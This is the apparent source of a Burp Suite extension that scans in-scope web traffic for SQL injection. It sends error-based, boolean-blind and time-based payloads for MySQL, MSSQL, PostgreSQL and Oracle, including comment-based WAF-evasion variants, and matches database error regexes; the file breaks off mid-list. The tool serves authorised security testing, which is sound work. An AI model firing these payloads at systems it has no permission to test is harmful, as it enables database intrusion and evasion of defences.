#!/usr/bin/env python
# -*- coding: utf-8 -*- 

from burp import ITab
from burp import IBurpExtender
from burp import IHttpListener
from burp import IContextMenuFactory
from burp import IMessageEditorController
from burp import IHttpRequestResponse
from burp import IHttpRequestResponseWithMarkers
from burp import IHttpService
from burp import ITextEditor
from javax.swing import JList
from javax.swing import JTable
from javax.swing import JFrame
from javax.swing import JLabel
from javax.swing import JPanel,JTextField
from javax.swing import JToggleButton
from javax.swing import JCheckBox
from javax.swing import JMenuItem
from javax.swing import JTextArea
from javax.swing import JTree
from javax.swing.tree import TreePath
from javax.swing import JPopupMenu
from javax.swing import JSplitPane
from javax.swing import JEditorPane
from javax.swing import JScrollPane
from javax.swing import JTabbedPane
from javax.swing import SwingUtilities
from javax.swing.table import TableRowSorter
from javax.swing.table import AbstractTableModel
from javax.swing.tree import DefaultMutableTreeNode
from javax.swing.tree import DefaultTreeCellRenderer
from javax.swing.tree import DefaultTreeModel
from javax.swing.text.html import HTMLEditorKit
from threading import Lock
from java.io import File
from java.net import URL
from java.net import URLEncoder
from java.awt import Color
from java.awt import Dimension
from java.awt import BorderLayout
from java.awt.event import MouseAdapter
from java.awt.event import ActionListener
from java.awt.event import AdjustmentListener
from java.util import LinkedList
from java.util import ArrayList
from java.lang import Runnable
from java.lang import Integer
from java.lang import String
from java.lang import Math
from thread import start_new_thread
from array import array
import datetime
import re, json, time

class BurpExtender(IBurpExtender, ITab, IHttpListener, IMessageEditorController, AbstractTableModel, IContextMenuFactory, IHttpRequestResponseWithMarkers, ITextEditor):
	def registerExtenderCallbacks(self, callbacks):
		self._callbacks = callbacks
		#Initialize callbacks to be used later

		self._helpers = callbacks.getHelpers()
		callbacks.setExtensionName("SQLi Detector")
		
		self._log = ArrayList()
		#_log used to store our outputs for a URL, which is retrieved later by the tool

		self._lock = Lock()
		#Lock is used for locking threads while updating logs in order such that no multiple updates happen at once
		
		self.intercept = 0

		self.FOUND = "Found"
		self.CHECK = "Possible! Check Manually"
		self.NOT_FOUND = "Not Found"
		#Static Values for output


		#Initialize GUI
		self.issuesTab()

		self.advisoryReqResp()

		self.configTab()

		self.blindSQLiTab()

		self.tabsInit()

		self.definecallbacks()


		print("Thank You for Installing SQL Injection Detector Tool")

		return

	#
	#Initialize Issues Tab displaying the JTree
	#
	def issuesTab(self):
		self.root = DefaultMutableTreeNode('Issues')

		frame = JFrame("Issues Tree")

		self.tree = JTree(self.root)
		self.rowSelected = ''
		self.tree.addMouseListener(mouseclick(self))
		self.issuepanel = JScrollPane()
		self.issuepanel.setPreferredSize(Dimension(300,450))
		self.issuepanel.getViewport().setView((self.tree))
		frame.add(self.issuepanel,BorderLayout.CENTER)

	#
	#Adding Issues to Issues TreePath
	#
	def addIssues(self, branch, branchData=None):
		if branchData == None:
			branch.add(DefaultMutableTreeNode('No valid data'))
		else:
			for item in branchData:
				branch.add(DefaultMutableTreeNode(item))
	def blindSQLiTab(self):
		blindSQLiConfig=JLabel("Blind SQLi Config")
		self.blindSQLi = JToggleButton("Blind SQLi Off", actionPerformed=self.startorstopBlindSQLi)
		self.blindSQLi.setBounds(40, 30, 200, 30)
		self.blindSQLiLabel=JLabel("Add the Blind SQLi Payloads or use the default list")
		self.blindSQLiLabel.setBounds(40, 60, 450, 30)
		self._cbMssqlBased = JCheckBox('MSSQL', False,actionPerformed=self.selectPayloads)
		self._cbMssqlBased.setToolTipText("Select database to include.")
		self._cbMssqlBased.setBounds(40, 80, 100, 30)
		self._cbMysqlBased = JCheckBox('MYSQL', False,actionPerformed=self.selectPayloads)
		self._cbMysqlBased.setToolTipText("Select database to include.")
		self._cbMysqlBased.setBounds(120, 80, 100, 30)
		self._cbPostgresBased = JCheckBox('POSTGRESQL', False,actionPerformed=self.selectPayloads)
		self._cbPostgresBased.setToolTipText("Select database to include.")
		self._cbPostgresBased.setBounds(200, 80, 150, 30)
		self._cbOracleBased = JCheckBox('ORACLE', False,actionPerformed=self.selectPayloads)
		self._cbOracleBased.setToolTipText("Select database to include.")
		self._cbOracleBased.setBounds(320, 80, 100, 30)
		self.blindSQLiPayloads = JTextArea("", 5, 30)
		blindSQLiPayloads = JScrollPane(self.blindSQLiPayloads)
		blindSQLiPayloads.setVerticalScrollBarPolicy(JScrollPane.VERTICAL_SCROLLBAR_AS_NEEDED)
		blindSQLiPayloads.setBounds(40, 130, 400, 100)
		self.blindSQLitab = JPanel()
		self.blindSQLitab.setLayout(None)
		self.blindSQLitab.setBounds(0, 0, 300, 300)
		self.blindSQLitab.add(blindSQLiConfig)
		self.blindSQLitab.add(self.blindSQLi)
		self.blindSQLitab.add(self.blindSQLiLabel)
		self.blindSQLitab.add(self._cbMssqlBased)
		self.blindSQLitab.add(self._cbMysqlBased)
		self.blindSQLitab.add(self._cbPostgresBased)
		self.blindSQLitab.add(self._cbOracleBased)
		self.blindSQLitab.add(blindSQLiPayloads)
		
	
	def selectPayloads(self,event):
		mysqlPayloads=["' and sleep(5) -- ","\" and sleep(5) -- "," and sleep(5) -- "," and 1337=(select 1337 from (select sleep(5))A) -- ","' and 1337=(select 1337 from (select sleep(5))A) -- ","\" and 1337=(select 1337 from (select sleep(5))A) -- ","';select sleep(5) -- ","\";select sleep(5) -- ","; select sleep(5) -- "]
		mssqlPayloads=["';waitfor delay '00:00:05' -- ","\";waitfor delay '00:00:05' -- ",";waitfor delay '00:00:05' -- "]
		postgresqlPayloads=[" and 1337=(select 1337 from pg_sleep(5)) -- ","\" and 1337=(select 1337 from pg_sleep(5)) -- ","' and 1337=(select 1337 from pg_sleep(5)) -- ","';select pg_sleep(5) -- ",";select pg_sleep(5) -- ","\";select pg_sleep(5) -- "]
		oraclePayloads=[" and 1337=dbms_pipe.receive_message(('a'),5) -- ","' and 1337=dbms_pipe.receive_message(('a'),5) -- ","\" and 1337=dbms_pipe.receive_message(('a'),5) -- ","';select case when 39=39 then 'a'||dbms_pipe.receive_message(('a'),5) else null end from dual  -- ","\";select case when 39=39 then 'a'||dbms_pipe.receive_message(('a'),5) else null end from dual  -- ","\";select case when 39=39 then 'a'||dbms_pipe.receive_message(1,5) else null end from dual -- "]
		self.finalPayloads=[]
		if(self._cbMysqlBased.isSelected()):
			self.finalPayloads=self.finalPayloads+mysqlPayloads
		
		if(self._cbMssqlBased.isSelected()):
			self.finalPayloads=self.finalPayloads+mssqlPayloads
		if(self._cbOracleBased.isSelected()):
			self.finalPayloads=self.finalPayloads+oraclePayloads
		
		if(self._cbPostgresBased.isSelected()):
			self.finalPayloads=self.finalPayloads+postgresqlPayloads
		
		textToDisplay="\n".join(self.finalPayloads)
		self.blindSQLiPayloads.setText(textToDisplay)
		





	def startorstopBlindSQLi(self, event):
		if self.blindSQLi.getText() == "Blind SQLi Off":
			self.blindSQLi.setText("Blind SQLi On")
			self.blindSQLi.setSelected(True)
			self.blindSQLiToggleValue = 1
		else:
			self.blindSQLi.setText("Blind SQLi Off")
			self.blindSQLi.setSelected(False)
			self.blindSQLiToggleValue = 0

	def configTab(self):
		Config = JLabel("Config")
		self.startButton = JToggleButton("Intercept Off", actionPerformed=self.startOrStop)
		self.startButton.setBounds(40, 30, 200, 30)
		self.delayPanel=JPanel()
		self.delayPanel.add(JLabel("Enter the Time delay between each parameter testing"))
		self.delayPanelTextField=JTextField()
		self.delayPanel.add(self.delayPanelTextField)
		self.autoScroll = JCheckBox("Auto Scroll")
		self.autoScroll.setBounds(40, 60, 200, 30)
		self.delayLabel=JLabel("Enter the delay between each parameter testing in sec: ")
		self.delayLabel.setBounds(40, 90, 450, 30)
		self.delayField=JTextField(10)
		self.delayField.setBounds(335, 90, 40, 25)
		self.parameterExclusionLabel=JLabel("Enter the parameters needed to excluded in the format(param1,param2): ")
		self.parameterExclusionLabel.setBounds(40, 120, 450, 30)
		self.parameterExclusionText = JTextArea("", 5, 30)
		parameterExclusionText = JScrollPane(self.parameterExclusionText)
		parameterExclusionText.setVerticalScrollBarPolicy(JScrollPane.VERTICAL_SCROLLBAR_AS_NEEDED)
		parameterExclusionText.setBounds(40, 150, 400, 100)
		self.configtab = JPanel()
		self.configtab.setLayout(None)
		self.configtab.setBounds(0, 0, 300, 300)
		self.configtab.add(Config)
		self.configtab.add(self.startButton)
		self.configtab.add(self.delayLabel)
		self.configtab.add(self.delayField)
		self.configtab.add(self.parameterExclusionLabel)
		self.configtab.add(parameterExclusionText)
		# self.configtab.add(JLabel("Enter the Time delay between each parameter testing"))
		self.configtab.add(self.autoScroll)

	def startOrStop(self, event):
		if self.startButton.getText() == "Intercept Off":
			self.startButton.setText("Intercept On")
			self.startButton.setSelected(True)
			self.intercept = 1
		else:
			self.startButton.setText("Intercept Off")
			self.startButton.setSelected(False)
			self.intercept = 0
	def advisoryReqResp(self):
		self.textfield = JEditorPane("text/html", "")
		self.kit = HTMLEditorKit()
		self.textfield.setEditorKit(self.kit)
		self.doc = self.textfield.getDocument()
		self.textfield.setEditable(0)
		self.advisorypanel = JScrollPane()
		self.advisorypanel.getVerticalScrollBar()
		self.advisorypanel.setPreferredSize(Dimension(300,450))
		self.advisorypanel.getViewport().setView((self.textfield))

		self.selectedreq = []

		self._requestViewer = self._callbacks.createMessageEditor(self, False)
		self._responseViewer = self._callbacks.createMessageEditor(self, False)
		self._texteditor = self._callbacks.createTextEditor()
		self._texteditor.setEditable(False)

	#
	#Initialize Trishul Tabs

	def tabsInit(self):
		self.logTable = Table(self)
		tableWidth = self.logTable.getPreferredSize().width
		self.logTable.getColumn("#").setPreferredWidth(Math.round(tableWidth / 50 * 0.1))
		self.logTable.getColumn("Method").setPreferredWidth(Math.round(tableWidth / 50 * 3))
		self.logTable.getColumn("URL").setPreferredWidth(Math.round(tableWidth / 50 * 40))
		self.logTable.getColumn("Parameters").setPreferredWidth(Math.round(tableWidth / 50 * 1))
		self.logTable.getColumn("SQLi").setPreferredWidth(Math.round(tableWidth / 50 * 4))
		self.logTable.getColumn("Request Time").setPreferredWidth(Math.round(tableWidth / 50 * 4))

		self.tableSorter = TableRowSorter(self)
		self.logTable.setRowSorter(self.tableSorter)

		self._bottomsplit = JSplitPane(JSplitPane.HORIZONTAL_SPLIT)
		self._bottomsplit.setDividerLocation(500)
		
		self.issuetab = JTabbedPane()
		# self.blindSQLitab=JTabbedPane()
		self.issuetab.addTab("Config",self.configtab)
		self.issuetab.addTab("Issues",self.issuepanel)
		self.issuetab.addTab("Blind SQLi", self.blindSQLitab)
		self._bottomsplit.setLeftComponent(self.issuetab)

		self.tabs = JTabbedPane()
		self.tabs.addTab("Advisory",self.advisorypanel)
		self.tabs.addTab("Request", self._requestViewer.getComponent())
		self.tabs.addTab("Response", self._responseViewer.getComponent())
		self.tabs.addTab("Highlighted Response", self._texteditor.getComponent())
		self._bottomsplit.setRightComponent(self.tabs)
		
		self._splitpane = JSplitPane(JSplitPane.VERTICAL_SPLIT)
		self._splitpane.setDividerLocation(450)
		self._splitpane.setResizeWeight(1)
		self.scrollPane = JScrollPane(self.logTable)
		self._splitpane.setLeftComponent(self.scrollPane)
		self.scrollPane.getVerticalScrollBar().addAdjustmentListener(autoScrollListener(self))
		self._splitpane.setRightComponent(self._bottomsplit)

	def definecallbacks(self):
		self._callbacks.registerHttpListener(self)
		self._callbacks.customizeUiComponent(self._splitpane)
		self._callbacks.customizeUiComponent(self.logTable)
		self._callbacks.customizeUiComponent(self.scrollPane)
		self._callbacks.customizeUiComponent(self._bottomsplit)
		self._callbacks.registerContextMenuFactory(self)
		self._callbacks.addSuiteTab(self)

	#
	#Menu Item to send Request to Trishul 
	#
	def createMenuItems(self, invocation):
		responses = invocation.getSelectedMessages()
		if responses > 0:
			ret = LinkedList()
			requestMenuItem = JMenuItem("Send request to SQLi Detector")

			for response in responses:
				requestMenuItem.addActionListener(handleMenuItems(self,response, "request")) 
			ret.add(requestMenuItem)
			return ret
		return None

	#
	#Highlighting Response
	#
	def markHttpMessage( self, requestResponse, responseMarkString ):
		responseMarkers = None
		if responseMarkString:
			response = requestResponse.getResponse()
			responseMarkBytes = self._helpers.stringToBytes( responseMarkString )
			start = self._helpers.indexOf( response, responseMarkBytes, False, 0, len( response ) )
			if -1 < start:
				responseMarkers = [ array( 'i',[ start, start + len( responseMarkBytes ) ] ) ]

		requestHighlights = [array( 'i',[ 0, 5 ] )]
		return self._callbacks.applyMarkers( requestResponse, requestHighlights, responseMarkers )
	
	def getTabCaption(self):
		return "SQL Injection Detector"

	def getUiComponent(self):
		return self._splitpane

	#
	#Table Model to display URL's and results based on the log size
	def getRowCount(self):
		try:
			return self._log.size()
		except:
			return 0

	def getColumnCount(self):
		return 6

	def getColumnName(self, columnIndex):
		data = ['#','Method', 'URL', 'Parameters',  'SQLi', "Request Time"]
		try:
			return data[columnIndex]
		except IndexError:
			return ""

	def getColumnClass(self, columnIndex):
		data = [Integer, String, String, Integer, String, String]
		try:
			return data[columnIndex]
		except IndexError:
			return ""
	#Get Data stored in log and display in the respective columns
	def getValueAt(self, rowIndex, columnIndex):
		logEntry = self._log.get(rowIndex)
		if columnIndex == 0:
			return rowIndex+1
		if columnIndex == 1:
			return logEntry._method
		if columnIndex == 2:
			return logEntry._url.toString()
		if columnIndex == 3:
			return len(logEntry._parameter)
		if columnIndex == 4:
			return logEntry._SQLiStatus
		if columnIndex == 5:
			return logEntry._req_time
		
		return ""

	def getHttpService(self):
		return self._currentlyDisplayedItem.getHttpService()

	def getRequest(self):
		return self._currentlyDisplayedItem.getRequest()

	def getResponse(self):
		return self._currentlyDisplayedItem.getResponse()
	def processHttpMessage(self, toolFlag, messageIsRequest, messageInf):
		if self.intercept == 1:
			if toolFlag == self._callbacks.TOOL_PROXY:
				if not messageIsRequest:
					requestInfo = self._helpers.analyzeRequest(messageInf)
					requeststr = requestInfo.getUrl()
					parameters = requestInfo.getParameters()
					param_new = [p for p in parameters if p.getType() != 2]
					if len(param_new) != 0:
						if self._callbacks.isInScope(URL(str(requeststr))):
							start_new_thread(self.sendRequestToSQLiDetector,(messageInf,))
		return
	
	def replaceInJSONRequestBody(self, oldjsonreq, param_name, param_value, value):
		"""
		Fully-recursive JSON body replacement.
		Handles dicts, lists of dicts, lists of scalars, and arbitrary nesting depth.
		The original had a Python gotcha: type(x is not dict) is always bool.
		Fixed version uses isinstance() throughout and iterates every list element.
		"""
		if isinstance(oldjsonreq, dict):
			for zz in list(oldjsonreq.keys()):
				if isinstance(oldjsonreq[zz], dict):
					# Recurse into nested object
					oldjsonreq[zz] = self.replaceInJSONRequestBody(oldjsonreq[zz], param_name, param_value, value)
				elif isinstance(oldjsonreq[zz], list):
					# Recurse into array (handles list-of-dicts at any depth)
					oldjsonreq[zz] = self.replaceInJSONRequestBody(oldjsonreq[zz], param_name, param_value, value)
				else:
					# Scalar value – replace if key and value both match
					if zz == param_name and (
						(str(oldjsonreq[zz]).lower() == str(param_value).lower()) or
						oldjsonreq[zz] is None
					):
						oldjsonreq[zz] = value
		elif isinstance(oldjsonreq, list):
			for idx in range(len(oldjsonreq)):
				item = oldjsonreq[idx]
				if isinstance(item, dict) or isinstance(item, list):
					oldjsonreq[idx] = self.replaceInJSONRequestBody(item, param_name, param_value, value)
				# scalar list items don't carry a key, so can't match param_name
		return oldjsonreq

	# ====================================================================
	# NEW HELPER METHODS
	# ====================================================================

	def detectParamContext(self, param_value):
		"""
		Determine injection context so payloads can be tailored:
		  'numeric' – pure integer or decimal (no quotes needed in query)
		  'uuid'    – UUID string (treated like string context)
		  'string'  – everything else
		"""
		val = str(param_value).strip()
		if re.match(r'^\d+(\.\d+)?$', val):
			return 'numeric'
		if re.match(r'^[0-9a-fA-F]{8}-[0-9a-fA-F]{4}-[0-9a-fA-F]{4}-[0-9a-fA-F]{4}-[0-9a-fA-F]{12}$', val, re.I):
			return 'uuid'
		return 'string'

	def getBooleanPayloadPairs(self, ctx):
		"""
		Return a list of (true_payload, false_payload) tuples for boolean-based
		blind detection.  Each pair must produce a clearly different response for
		the false condition vs the true condition.

		Includes WAF-evasion variants using comment-based whitespace substitution.
		Two confirmed pairs → FOUND; one → Possible.
		"""
		if ctx == 'numeric':
			return [
				(' AND 1=1-- -',              ' AND 1=2-- -'),
				(' AND 2=2-- -',              ' AND 2=3-- -'),
				(' AND/**/1=1-- -',           ' AND/**/1=2-- -'),   # WAF evasion
				(' OR 1=1-- -',               ' OR 1=2-- -'),        # OR-context
			]
		else:
			# String / UUID context – need to close the string first
			return [
				("' AND '1'='1'-- -",         "' AND '1'='2'-- -"),
				("\" AND \"1\"=\"1\"-- -",     "\" AND \"1\"=\"2\"-- -"),
				("' AND 'x'='x'-- -",         "' AND 'x'='y'-- -"),
				("'/**/AND/**/'1'='1'-- -",   "'/**/AND/**/'1'='2'-- -"),  # WAF evasion
			]

	def getTimeBasedPayloads(self, ctx):
		"""
		Return context-aware time-based payloads covering MySQL, MSSQL,
		PostgreSQL, and Oracle.  Each payload requests a 5-second delay.
		Numeric context uses no quotes; string context uses single or double
		quotes.  WAF-evasion variants use inline comments instead of spaces.
		"""
		if ctx == 'numeric':
			return [
				# MySQL
				' AND SLEEP(5)-- -',
				' AND 1337=(SELECT 1337 FROM (SELECT SLEEP(5))A)-- -',
				# MSSQL
				'; WAITFOR DELAY \'0:0:5\'-- -',
				# PostgreSQL
				' AND 1337=(SELECT 1337 FROM PG_SLEEP(5))-- -',
				# Oracle
				' AND 1337=DBMS_PIPE.RECEIVE_MESSAGE((\'a\'),5)-- -',
				# WAF-evasion (comment whitespace)
				' AND/**/SLEEP(5)-- -',
				' AND/**/(SELECT*FROM(SELECT(SLEEP(5)))A)-- -',
			]
		else:
			return [
				# MySQL – single quote context
				"' AND SLEEP(5)-- -",
				"' AND 1337=(SELECT 1337 FROM (SELECT SLEEP(5))A)-- -",
				# MSSQL – single quote
				"'; WAITFOR DELAY '0:0:5'-- -",
				# PostgreSQL – single quote
				"' AND 1337=(SELECT 1337 FROM PG_SLEEP(5))-- -",
				# Oracle – single quote
				"' AND 1337=DBMS_PIPE.RECEIVE_MESSAGE(('a'),5)-- -",
				# MySQL – double quote context
				"\" AND SLEEP(5)-- -",
				"\"; WAITFOR DELAY '0:0:5'-- -",
				"\" AND 1337=(SELECT 1337 FROM PG_SLEEP(5))-- -",
				# WAF evasion variants
				"' AND/**/SLEEP(5)-- -",
				"'/**/AND/**/(SELECT*FROM(SELECT(SLEEP(5)))A)-- -",
			]

	def extractPathParams(self, requestURL):
		"""
		Walk every segment of the URL path and return (segment_value, segment_index)
		for segments that look like numeric IDs or UUIDs.
		These are common injection points that Burp's parameter parser misses entirely.

		Returns: list of (str, int) tuples
		"""
		path = requestURL.getPath()
		segments = path.split('/')
		result = []
		uuid_re = re.compile(
			r'^[0-9a-fA-F]{8}-[0-9a-fA-F]{4}-[0-9a-fA-F]{4}-[0-9a-fA-F]{4}-[0-9a-fA-F]{12}$',
			re.I
		)
		for idx, seg in enumerate(segments):
			if not seg:
				continue
			if re.match(r'^\d+$', seg) or uuid_re.match(seg):
				result.append((seg, idx))
		return result

	def buildRequestWithPathSegment(self, request, requestURL, seg_idx, new_value):
		"""
		Clone the request but with path segment at seg_idx replaced by new_value.
		Only touches the first line (request line) to avoid corrupting Host headers.

		Returns modified request as byte array, or original on error.
		"""
		try:
			request_str = self._helpers.bytesToString(request)
			path = requestURL.getPath()
			segments = path.split('/')
			if seg_idx >= len(segments):
				return request
			segments[seg_idx] = new_value
			new_path = '/'.join(segments)
			# Replace ONLY in the request line, not anywhere else in the headers
			newline_pos = request_str.find('\n')
			if newline_pos == -1:
				return request
			first_line = request_str[:newline_pos]
			rest      = request_str[newline_pos:]
			new_first_line = first_line.replace(path, new_path, 1)
			return self._helpers.stringToBytes(new_first_line + rest)
		except Exception as e:
			print("[buildRequestWithPathSegment] " + str(e))
			return request

	def testPathParams(self, Comp_req, request, requestURL, requestBody, headers,
	                   param_new, resultsqli, sqlireqresp, sqli_description,
	                   excludedParameters, delay, sqliflag):
		"""
		Extract numeric and UUID path segments from the URL, run the full
		detection pipeline (error-based → boolean-blind → time-based-with-baseline)
		on each, and append results to the caller's lists in-place.

		Uses PathParam objects so that the existing tree/advisory UI can display
		path-param findings exactly like regular parameter findings.

		Returns updated sqliflag.
		"""
		path_segs = self.extractPathParams(requestURL)
		if not path_segs:
			return sqliflag

		# error_array is normally set inside the per-parameter loop;
		# use getattr so we don't crash if param_new was empty.
		ea = getattr(self, 'error_array', [])

		for (seg_val, seg_idx) in path_segs:
			param_name = "path[" + str(seg_idx) + "]=" + seg_val
			if param_name in excludedParameters:
				continue

			pp = PathParam(param_name, seg_val, seg_idx)
			param_new.append(pp)

			score    = 0
			SQLiimp  = self.NOT_FOUND
			pp_ctx   = self.detectParamContext(seg_val)
			pp_desc  = ""
			pp_atk   = None
			pp_found = None

			# --- Stage 1: Error-Based ---
			for kk in ['"', ';', "'"]:
				test_val = seg_val + kk
				mod_req = self.buildRequestWithPathSegment(
					request, requestURL, seg_idx, self._helpers.urlEncode(test_val))
				atk  = self.makeRequest(Comp_req, mod_req)
				resp = atk.getResponse()
				resp_body = resp[self._helpers.analyzeResponse(resp).getBodyOffset():].tostring()
				for j in ea:
					if re.search(j, resp_body):
						pp_desc  = ("[Path Param – Error-Based] SQL error matched regex '" + j +
						            "' in path segment <b>" + seg_val + "</b> (position " +
						            str(seg_idx) + "). Confirm with SQLMap or Ghauri.")
						score   += 3
						pp_atk   = atk
						pp_found = True
						break
				if pp_found:
					break

			# --- Stage 2: Boolean-Based Blind ---
			if pp_found is None:
				bl_atk  = self.makeRequest(Comp_req, request)
				bl_resp = bl_atk.getResponse()
				bl_len  = len(bl_resp[self._helpers.analyzeResponse(bl_resp).getBodyOffset():].tostring())
				bl_st   = self._helpers.analyzeResponse(bl_resp).getStatusCode()

				bool_pairs     = self.getBooleanPayloadPairs(pp_ctx)
				bool_confirmed = 0
				bool_last_atk  = None
				b_t_len = b_f_len = b_t_st = b_f_st = 0

				for (true_pl, false_pl) in bool_pairs:
					t_req = self.buildRequestWithPathSegment(
						request, requestURL, seg_idx,
						self._helpers.urlEncode(seg_val + true_pl))
					f_req = self.buildRequestWithPathSegment(
						request, requestURL, seg_idx,
						self._helpers.urlEncode(seg_val + false_pl))
					t_atk  = self.makeRequest(Comp_req, t_req)
					t_resp = t_atk.getResponse()
					t_len  = len(t_resp[self._helpers.analyzeResponse(t_resp).getBodyOffset():].tostring())
					t_st   = self._helpers.analyzeResponse(t_resp).getStatusCode()
					f_atk  = self.makeRequest(Comp_req, f_req)
					f_resp = f_atk.getResponse()
					f_len  = len(f_resp[self._helpers.analyzeResponse(f_resp).getBodyOffset():].tostring())
					f_st   = self._helpers.analyzeResponse(f_resp).getStatusCode()
					TOL = 50
					true_ok    = (abs(t_len - bl_len) <= TOL and t_st == bl_st)
					false_diff = (abs(f_len - bl_len) > TOL  or  f_st != bl_st)
					t_f_diff   = (abs(t_len - f_len)  > TOL  or  t_st != f_st)
					if true_ok and false_diff and t_f_diff:
						bool_confirmed += 1
						bool_last_atk   = t_atk
						b_t_len = t_len; b_f_len = f_len
						b_t_st  = t_st;  b_f_st  = f_st
						if bool_confirmed >= 2:
							break

				if bool_confirmed >= 2:
					score   += 2
					pp_desc  = ("[Path Param – Boolean-Based Blind] Differential confirmed "
					            "with 2 independent pairs in path segment <b>" + seg_val +
					            "</b>. TRUE: " + str(b_t_len) + " bytes/" + str(b_t_st) +
					            ", FALSE: " + str(b_f_len) + " bytes/" + str(b_f_st) +
					            ". Confirm with SQLMap or Ghauri.")
					pp_atk   = bool_last_atk
					pp_found = True
				elif bool_confirmed == 1:
					score   += 1
					pp_desc  = ("[Path Param – Boolean-Based Blind – Tentative] Single-pair "
					            "differential in path segment <b>" + seg_val +
					            "</b>. Confirm with SQLMap or Ghauri.")
					pp_atk   = bool_last_atk
					pp_found = True

			# --- Stage 3: Time-Based with Baseline ---
			if pp_found is None:
				bl_times = []
				for _b in range(3):
					_t0 = time.time()
					self.makeRequest(Comp_req, request)
					bl_times.append(time.time() - _t0)
				baseline_rtt = sum(bl_times) / len(bl_times)
				threshold    = baseline_rtt + 4.5

				for tp in self.getTimeBasedPayloads(pp_ctx):
					tp_req = self.buildRequestWithPathSegment(
						request, requestURL, seg_idx,
						self._helpers.urlEncode(seg_val + tp))
					tp_t0   = time.time()
					tp_atk  = self.makeRequest(Comp_req, tp_req)
					tp_diff = time.time() - tp_t0
					if tp_diff >= threshold:
						# Confirm: send the same payload a second time
						tp2_t0   = time.time()
						tp2_atk  = self.makeRequest(Comp_req, tp_req)
						tp2_diff = time.time() - tp2_t0
						if tp2_diff >= threshold:
							score   += 2
							pp_desc  = ("[Path Param – Time-Based Blind] Consistent delay of ~" +
							            str(round(tp_diff, 2)) + "s (baseline: " +
							            str(round(baseline_rtt, 2)) + "s) for payload <b>" + tp +
							            "</b> in path segment <b>" + seg_val +
							            "</b>. Confirmed on 2 requests. Confirm with SQLMap.")
							pp_atk   = tp_atk
							pp_found = True
							break

			# Ensure we always store a request/response even for Not Found segments
			if pp_atk is None:
				pp_atk = self.makeRequest(Comp_req, request)

			sqlireqresp.append(pp_atk)
			sqli_description.append(pp_desc)

			if score >= 2:
				SQLiimp = self.FOUND
			elif score >= 1:
				SQLiimp = self.CHECK
			resultsqli.append(SQLiimp)
			sqliflag = self.checkBetterScore(score, sqliflag)
			time.sleep(delay)

		return sqliflag

	# ====================================================================
	# END NEW HELPER METHODS
	# ====================================================================

	def sendRequestToSQLiDetector(self,messageInfo):
		request = messageInfo.getRequest()
		req_time = datetime.datetime.today()
		requestURL = self._helpers.analyzeRequest(messageInfo).getUrl()
		messageInfo = self._callbacks.makeHttpRequest(self._helpers.buildHttpService(str(requestURL.getHost()), int(requestURL.getPort()), requestURL.getProtocol() == "https"), request)
		resp_time = datetime.datetime.today()
		time_taken = (resp_time - req_time).total_seconds()
		response = messageInfo.getResponse()
		#initialozations of default value
		SQLiimp = self.NOT_FOUND
		Comp_req = messageInfo
		requestInfo = self._helpers.analyzeRequest(messageInfo)
		self.content_resp = self._helpers.analyzeResponse(response)
		requestURL = requestInfo.getUrl()
		requestBody=request[requestInfo.getBodyOffset():].tostring()
		parameters = requestInfo.getParameters()
		requeststring = self._helpers.bytesToString(request)
		headers = requestInfo.getHeaders()
		#Used to obtain GET, POST and JSON parameters from burp api
		param_new = [p for p in parameters if p.getType() == 0 or p.getType() == 1 or p.getType() == 6]
		i = 0
		sqliflag=0
		resultsqli = []
		sqlireqresp = []
		sqli_description = []
		excludedParameters=self.parameterExclusionText.getText().split(",")
		try:
			delay=float(self.delayField.getText())
		except Exception as e:
			delay=0
		for i in range(len(param_new)):
			name =  param_new[i].getName()
			if(name not in excludedParameters):

				ptype =  param_new[i].getType()
				param_value = param_new[i].getValue()
				SQLiimp = self.NOT_FOUND
				score = 0
				singleQuoteValue=['\'','\'\'','\'\'\'','\'\'\'\'']

				orig_time = datetime.datetime.today()
			
				score=0
				self.error_array = ["SQL syntax.*?MySQL","Warning.*?\\Wmysqli?_","MySQLSyntaxErrorException","valid MySQL result","check the manual that (corresponds to|fits) your MySQL server version","Unknown column '[^ ]+' in 'field list'","MySqlClient\\.","com\\.mysql\\.jdbc","Zend_Db_(Adapter|Statement)_Mysqli_Exception","Pdo[./_\\\\]Mysql","MySqlException","SQLSTATE\\[\\d+\\]: Syntax error or access violation","check the manual that (corresponds to|fits) your MariaDB server version","check the manual that (corresponds to|fits) your Drizzle server version","MemSQL does not support this type of query","is not supported by MemSQL","unsupported nested scalar subselect","PostgreSQL.*?ERROR","Warning.*?\\Wpg_","valid PostgreSQL result","Npgsql\\.","PG::SyntaxError:","org\\.postgresql\\.util\\.PSQLException","ERROR:\\s\\ssyntax error at or near","ERROR: parser: parse error at or near","PostgreSQL query failed","org\\.postgresql\\.jdbc","Pdo[./_\\\\]Pgsql","PSQLException","Driver.*? SQL[\\-\\_\\ ]*Server","OLE DB.*? SQL Server","\\bSQL Server[^&lt;&quot;]+Driver","Warning.*?\\W(mssql|sqlsrv)_","\\bSQL Server[^&lt;&quot;]+[0-9a-fA-F]{8}","System\\.Data\\.SqlClient\\.SqlException\\.(SqlException|SqlConnection\\.OnError)","(?s)Exception.*?\\bRoadhouse\\.Cms\\.","Microsoft SQL Native Client error '[0-9a-fA-F]{8}","\\[SQL Server\\]","ODBC SQL Server Driver","ODBC Driver \\d+ for SQL Server","SQLServer JDBC Driver","com\\.jnetdirect\\.jsql","macromedia\\.jdbc\\.sqlserver","Zend_Db_(Adapter|Statement)_Sqlsrv_Exception","com\\.microsoft\\.sqlserver\\.jdbc","Pdo[./_\\\\](Mssql|SqlSrv)","SQL(Srv|Server)Exception","Unclosed quotation mark after the character string","Microsoft Access (\\d+ )?Driver","JET Database Engine","Access Database Engine","ODBC Microsoft Access","Syntax error \\(missing operator\\) in query expression","\\bORA-\\d{5}","Oracle error","Oracle.*?Driver","Warning.*?\\W(oci|ora)_","quoted string not properly terminated","SQL command not properly ended","macromedia\\.jdbc\\.oracle","oracle\\.jdbc","Zend_Db_(Adapter|Statement)_Oracle_Exception","Pdo[./_\\\\](Oracle|OCI)","OracleException","CLI Driver.*?DB2","DB2 SQL error","\\bdb2_\\w+\\(","SQLCODE[=:\\d, -]+SQLSTATE","com\\.ibm\\.db2\\.jcc","Zend_Db_(Adapter|Statement)_Db2_Exception","Pdo[./_\\\\]Ibm","DB2Exception","ibm_db_dbi\\.ProgrammingError","Warning.*?\\Wifx_","Exception.*?Informix","Informix ODBC Driver","ODBC Informix driver","com\\.informix\\.jdbc","weblogic\\.jdbc\\.informix","Pdo[./_\\\\]Informix","IfxException","Dynamic SQL 